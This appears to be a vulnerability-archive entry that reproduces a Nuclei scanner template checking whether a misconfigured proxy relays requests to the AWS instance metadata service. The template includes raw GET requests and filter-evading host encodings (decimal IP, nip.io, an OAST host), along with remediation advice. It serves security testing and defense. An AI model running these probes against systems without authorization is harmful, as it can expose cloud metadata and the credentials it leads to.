---
title: 'metadata-service-aws: Amazon AWS Metadata Service Check'
cve: ''
severity: 高危
type: ''
vendor: ''
product: metadata service aws
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/proxy/metadata-aws.yaml
biupoc_url: https://poc.biu.life/ti/dMOcKCrcIPkf_-UEFZg6M4CbMKk6qj5ke72C6XlzjsHIq6PaJuReyXiv2tJUxYh-a8Hjdce9aHC4R4Zf2Si8H52sZeV9fQ
references:
- https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html
- https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/ec2-instance-metadata.html
- https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instancedata-data-retrieval.html
- https://github.com/aws/amazon-ec2-metadata-mock
- https://medium.com/@nikitazabelin/aws-understanding-instance-metadata-service-imds-and-how-to-enable-imdsv2-c265252f4455
- https://stackoverflow.com/questions/64595032/how-to-tell-what-version-of-instance-metadata-serviceimds-ec2-instance-is-usin
- https://aws.amazon.com/about-aws/whats-new/2022/01/instance-tags-amazon-ec2-instance-metadata-service/
---

# metadata-service-aws: Amazon AWS Metadata Service Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dMOcKCrcIPkf_-UEFZg6M4CbMKk6qj5ke72C6XlzjsHIq6PaJuReyXiv2tJUxYh-a8Hjdce9aHC4R4Zf2Si8H52sZeV9fQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：metadata service aws
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The host is configured as a proxy which allows access to the metadata provided by a cloud provider such as AWS or OVH. This could allow significant access to the host/infrastructure.

## PoC

```yaml
id: metadata-service-aws

# This attack abuses a misconfigured proxy that allows access to the metadata
# IP or a name which resolves to the IP. A standard proxy request is made to
# the proxy using the full metadata URL, which the proxy will fulfill to its
# own metadata service.
#
# The proxy may also be vulnerable to host/port enumeration on localhost or
# inside the private network.
info:
  name: Amazon AWS Metadata Service Check
  author: sullo,DhiyaneshDk
  severity: critical
  description: The host is configured as a proxy which allows access to the metadata provided by a cloud provider such as AWS or OVH. This could allow significant access to the host/infrastructure.
  remediation: Disable the proxy or restrict configuration to only allow access to approved hosts/ports. Upgrade to IMDSv2 if possible.
  reference:
    - https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/ec2-instance-metadata.html
    - https://blog.projectdiscovery.io/abusing-reverse-proxies-metadata/
    - https://www.mcafee.com/blogs/enterprise/cloud-security/how-an-attacker-could-use-instance-metadata-to-breach-your-app-in-aws/
    - https://twitter.com/Random_Robbie/status/1268186743657947137
    - https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery#
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N
    cvss-score: 9.3
    cwe-id: CWE-441
  metadata:
    max-request: 4
  tags: exposure,proxy,aws,amazon,misconfig,metadata,vuln

http:
  - raw:
      - |+
        GET http://{{hostval}}/latest/meta-data/ HTTP/1.1
        Host: {{hostval}}

    payloads:
      hostval:
        - aws.oast.online
        - 169.254.169.254
        - 2852039166 # decimal encoding
        - 169.254.169.254.nip.io
    unsafe: true
    matchers:
      - type: word
        part: body
        words:
          - "public-ipv4"
          - "privateIp"
        condition: or
# digest: 4b0a004830460221009b2b3b1dc1c6a98c9afa736677257771c67132f497187a5b1f1387493fc0554a022100db5ac0d5b99a3de287206c25348ae1ea6f9e4c0f12f37405cda923d4d482ef64:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_metadata-service-aws-amazon-aws-metadata-service-check.yaml`](../../pocs/2025/2025_metadata-service-aws-amazon-aws-metadata-service-check.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/proxy/metadata-aws.yaml
- https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html
- https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/ec2-instance-metadata.html
- https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instancedata-data-retrieval.html
- https://github.com/aws/amazon-ec2-metadata-mock
- https://medium.com/@nikitazabelin/aws-understanding-instance-metadata-service-imds-and-how-to-enable-imdsv2-c265252f4455
- https://stackoverflow.com/questions/64595032/how-to-tell-what-version-of-instance-metadata-serviceimds-ec2-instance-is-usin
- https://aws.amazon.com/about-aws/whats-new/2022/01/instance-tags-amazon-ec2-instance-metadata-service/
